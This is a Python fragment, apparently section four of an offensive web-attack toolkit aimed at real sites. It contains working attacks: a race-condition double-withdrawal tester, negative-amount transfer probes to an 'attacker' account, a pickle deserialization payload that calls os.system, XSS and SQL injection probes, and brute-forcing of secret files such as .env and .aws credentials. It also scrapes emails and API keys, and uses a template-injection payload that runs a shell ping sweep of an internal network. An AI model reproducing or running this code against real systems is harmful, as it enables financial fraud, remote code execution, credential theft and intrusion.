class RaceConditionExploiter:
    def __init__(self, url): self.url = url
    def scan(self):
        endpoints = []
        for path in ['/api/withdraw', '/withdraw', '/wallet/withdraw', '/api/v1/withdraw']:
            test_url = f"{self.url}{path}"
            r = safe_request("GET", test_url)
            if r and r.status_code in (200, 405): endpoints.append(test_url)
        results = []
        for url in endpoints:
            successes = 0; lock = threading.Lock()
            def send():
                nonlocal successes
                r = safe_request("POST", url, data={"amount": 1})
                if r and r.status_code == 200:
                    with lock: successes += 1
            threads = [threading.Thread(target=send) for _ in range(20)]
            [t.start() for t in threads]; [t.join(timeout=5) for t in threads]
            if successes >= 15: results.append(url)
        return results

class BankScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        issues = []
        paths = ['/transfer', '/api/transfer', '/payment', '/api/payment']
        for path in paths:
            test_url = f"{self.url}{path}"
            for a in ["-1000","-1","0","0.01","999999999"]:
                r = safe_request("POST", test_url, data={"amount": a, "to": "attacker"})
                if r and r.status_code == 200 and len(r.text) < 100:
                    issues.append(f"{path} amount={a} accepted")
        return issues

class ExploitEngine:
    def __init__(self, url): self.url = url
    def scan(self):
        for ep in ["/login","/api/login","/upload"]:
            try:
                class Evil:
                    def __reduce__(self): return (os.system, ("echo vulnerable",))
                payload = base64.b64encode(pickle.dumps(Evil())).decode()
                r = safe_request("POST", f"{self.url}{ep}", data={"data":payload})
                if r and "vulnerable" in r.text: return True
            except: pass
        return False

class WAFDetector:
    def __init__(self, url): self.url = url
    def scan(self):
        det = []
        r = safe_request("GET", self.url)
        if r:
            if "cf-ray" in str(r.headers).lower(): det.append("Cloudflare")
            if "Mod_Security" in str(r.headers).lower(): det.append("ModSecurity")
        r2 = safe_request("GET", f"{self.url}/?q=<script>alert(1)</script>")
        if r2 and r2.status_code in (403,406): det.append("Generic WAF")
        return det

class DNSDeepScanner:
    def __init__(self, d): self.d = d
    def scan(self):
        out = {}
        try:
            result = subprocess.run(["nslookup", "-type=A", self.d], capture_output=True, text=True, timeout=5)
            if result.returncode == 0: out["A"] = re.findall(r"Address: (.+)", result.stdout)
        except: pass
        return out

class EmailSecurityScanner:
    def __init__(self, d): self.d = d
    def scan(self):
        out = {"SPF": False, "DMARC": False, "DKIM": False}
        try:
            txt = subprocess.run(["nslookup", "-type=TXT", self.d], capture_output=True, text=True, timeout=5)
            if txt.returncode == 0 and "v=spf1" in txt.stdout: out["SPF"] = True
            dmarc = subprocess.run(["nslookup", "-type=TXT", f"_dmarc.{self.d}"], capture_output=True, text=True, timeout=5)
            if dmarc.returncode == 0 and "v=DMARC1" in dmarc.stdout: out["DMARC"] = True
            for sel in ["default","google","selector1","selector2"]:
                dkim = subprocess.run(["nslookup", "-type=TXT", f"{sel}._domainkey.{self.d}"], capture_output=True, text=True, timeout=5)
                if dkim.returncode == 0 and "v=DKIM1" in dkim.stdout: out["DKIM"] = True; break
        except: pass
        return out

class ContentDiscovery:
    def __init__(self, url): self.url = url
    def scan(self):
        words = ["admin","login","backup","uploads","robots.txt","wp-admin","phpmyadmin","cpanel",
                 "webmail","dashboard","config","database","db","backup.sql",".git",".env",
                 "config.php","wp-config.php","phpinfo.php","info.php","api","v1","v2","graphql",
                 "swagger","docs","readme.md","changelog","tmp","temp","cache","logs","log",
                 "error.log","access.log","debug","test","dev","staging","development",
                 "assets","static","media","files","downloads","upload","adminer","admin.php",
                 "administrator","wp-login.php","user","users","account","profile","settings",
                 "configuration","setup","install","cron","cron.php","worker","jobs","tasks",
                 "api/v1","api/v2","api/v3","rest","soap","wsdl","backup.zip","backup.tar.gz",
                 "site.zip","www.zip","backup-db.sql","server-status","server-info","status",
                 "health","ping","metrics",".htaccess",".htpasswd",".bashrc",".bash_history",
                 ".mysql_history","composer.json","package.json","Gemfile","Dockerfile",
                 "docker-compose.yml","web.config","app.config","application.properties",
                 "application.yml",".aws",".gcloud",".azure","credentials","secrets","tokens",
                 "vpn","proxy","gateway","portal","sso","oauth","openid"]
        if not DEEP_MODE: words = words[:20]
        found = []
        for w in words:
            r = safe_request("GET", f"{self.url}/{w}", allow_redirects=False)
            if r and r.status_code == 200 and len(r.text) > 10: found.append(w)
        return found

class XSSScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in ['<script>alert("XSS")</script>', '"><img src=x onerror=alert(1)>']:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(re.escape(p), r.text): return [p]
        return []

class SQLiScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in ["' OR '1'='1", "' OR 1=1--"]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(r'(SQL syntax|mysql_fetch|Unclosed quotation)', r.text): return [p]
        return []

class SensitiveDataExtractor:
    def __init__(self, url): self.url = url
    def scan(self):
        r = safe_request("GET", self.url)
        emails, apis = [], []
        if r:
            emails = list(set(re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", r.text)))[:5]
            apis = list(set(re.findall(r"[a-zA-Z0-9_\-]{32,}", r.text)))[:5]
        return {"emails": emails, "api_keys": apis}

class IPIntelligence:
    def __init__(self, domain, url):
        self.domain = domain; self.url = url
        self.results = {"real_ip": None, "ip_info": {}, "internal_hosts": [], "internal_services": {}}
    def scan(self):
        log_print("🌐 IP Intelligence Scanner...")
        self._detect_real_ip()
        if self.results["real_ip"]:
            self._get_ip_info(self.results["real_ip"])
        if DEEP_MODE:
            self._scan_internal_network()
        log_print(f"   Real IP: {self.results['real_ip'] or 'Not found'}")
        log_print(f"   Internal Hosts: {len(self.results['internal_hosts'])}")
        return self.results
    def _detect_real_ip(self):
        methods = [
            lambda: socket.gethostbyname(self.domain),
            lambda: socket.gethostbyname(f"mail.{self.domain}"),
            lambda: socket.gethostbyname(f"ftp.{self.domain}"),
        ]
        for method in methods:
            try:
                ip = method()
                if ip and not any(ip.startswith(cf) for cf in ["104.16","172.64","188.114"]):
                    self.results["real_ip"] = ip; break
            except: continue
    def _get_ip_info(self, ip):
        try:
            r = requests.get(f"http://ip-api.com/json/{ip}", timeout=5)
            if r.status_code == 200: self.results["ip_info"] = r.json()
        except: pass
    def _scan_internal_network(self):
        try:
            cmd = "for i in $(seq 1 20); do ping -c 1 -W 1 192.168.1.$i > /dev/null 2>&1 && echo 192.168.1.$i; done"
            payload = f"{{{{ config.__class__.__init__.__globals__['os'].popen('{cmd}').read() }}}}"
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(payload)}")
            if r and r.text.strip():
                self.results["internal_hosts"] = [h.strip() for h in r.text.split('\n') if h.strip()]
        except: pass

print("✅ تم تثبيت القسم 4 من 5")
